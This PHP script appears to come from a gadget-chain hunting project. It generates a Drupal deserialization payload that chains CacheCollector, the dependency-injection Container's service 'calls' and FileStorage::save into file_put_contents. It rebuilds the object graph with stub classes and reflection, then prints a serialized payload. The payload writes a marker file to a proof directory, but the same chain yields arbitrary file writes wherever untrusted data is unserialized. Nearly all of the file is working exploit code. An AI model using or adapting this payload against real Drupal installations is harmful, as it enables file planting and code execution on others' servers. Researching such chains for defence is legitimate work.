<?php
/**
 * PHP deserialization-chain payload generator
 * project: drupal  chain: fw-cachecollector-calls-filestorage
 * chain: E1 → CacheCollector::destruct` → `updateCache` → `Container` `class`+`calls` branches → `FileStorage::save → file_put_contents` — `FileStorage.php:55
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-cachecollector-calls-filestorage.php > payload.ser
 */

namespace Drupal\Core\Discovery {
#[\AllowDynamicProperties]
class YamlCacheCollectorDiscovery {
    public $name;
    public $directories;
    public $yamlCacheCollector;
}
}

namespace Drupal\Core\State {
#[\AllowDynamicProperties]
class State {
    public $cid;
    public $tags;
    public $cache;
    public $lock;
    public $keysToPersist;
    public $keysToRemove;
    public $storage;
    public $cacheCreated;
    public $cacheInvalidated;
    public $cacheLoaded;
    public $keyValueStore;
    public $keysSetDuringRequest;
}
}

namespace Drupal\Component\DependencyInjection {
#[\AllowDynamicProperties]
class Container {
    public $parameters;
    public $aliases;
    public $serviceDefinitions;
    public $services;
    public $privateServices;
    public $loading;
    public $frozen;
}
}

namespace Drupal\Core\Lock {
#[\AllowDynamicProperties]
class NullLockBackend {
    public $lockId;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Drupal\\Core\\Discovery\\YamlCacheCollectorDiscovery'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00name", "\x00*\x00directories", "\x00*\x00yamlCacheCollector"];
setp($v1, "name", "hunt");
setp($v1, "directories", []);
$v4 = (new \ReflectionClass('Drupal\\Core\\State\\State'))->newInstanceWithoutConstructor();
$v4->__props = ["\x00*\x00cid", "\x00*\x00tags", "\x00*\x00cache", "\x00*\x00lock", "\x00*\x00keysToPersist", "\x00*\x00keysToRemove", "\x00*\x00storage", "\x00*\x00cacheCreated", "\x00*\x00cacheInvalidated", "\x00*\x00cacheLoaded", "\x00*\x00keyValueStore", "\x00*\x00keysSetDuringRequest"];
setp($v4, "cid", "hunt");
setp($v4, "tags", []);
$v7 = (new \ReflectionClass('Drupal\\Component\\DependencyInjection\\Container'))->newInstanceWithoutConstructor();
$v7->__props = ["\x00*\x00parameters", "\x00*\x00aliases", "\x00*\x00serviceDefinitions", "\x00*\x00services", "\x00*\x00privateServices", "\x00*\x00loading", "\x00*\x00frozen"];
setp($v7, "parameters", []);
setp($v7, "aliases", []);
setp($v7, "serviceDefinitions", ["hunt" => "a:3:{s:5:\"class\";s:39:\"Drupal\\Component\\PhpStorage\\FileStorage\";s:9:\"arguments\";a:1:{i:0;a:2:{s:9:\"directory\";s:43:\"/data/phpggc-hunt/projects/drupal/exh/proof\";s:3:\"bin\";s:0:\"\";}}s:5:\"calls\";a:1:{i:0;a:2:{i:0;s:4:\"save\";i:1;a:2:{i:0;s:39:\"fw-cachecollector-calls-filestorage.txt\";i:1;s:14:\"HUNT_FW_drupal\";}}}}"]);
setp($v7, "services", []);
setp($v7, "privateServices", []);
setp($v7, "loading", []);
setp($v7, "frozen", true);
setp($v4, "cache", $v7);
$v16 = (new \ReflectionClass('Drupal\\Core\\Lock\\NullLockBackend'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00*\x00lockId"];
setp($v16, "lockId", null);
setp($v4, "lock", $v16);
setp($v4, "keysToPersist", ["hunt" => true]);
setp($v4, "keysToRemove", []);
setp($v4, "storage", ["hunt" => "HUNT"]);
setp($v4, "cacheCreated", null);
setp($v4, "cacheInvalidated", false);
setp($v4, "cacheLoaded", false);
setp($v4, "keyValueStore", null);
setp($v4, "keysSetDuringRequest", []);
setp($v1, "yamlCacheCollector", $v4);

echo hunt_ws($v1);
}
